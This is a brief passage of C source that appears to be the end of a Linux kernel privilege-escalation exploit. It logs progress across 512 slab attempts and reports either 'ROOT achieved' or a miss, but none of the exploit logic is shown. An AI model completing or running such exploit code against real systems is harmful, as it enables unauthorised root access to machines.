        if ((pi & 31) == 31) { printf("[Fp] %d/512\n", pi); fflush(0); }
    }
    printf("[F] %s\n", got ? "ROOT achieved" : "no live slab hit this boot");
    fflush(0);
    park_forever("fork-slab done");
}
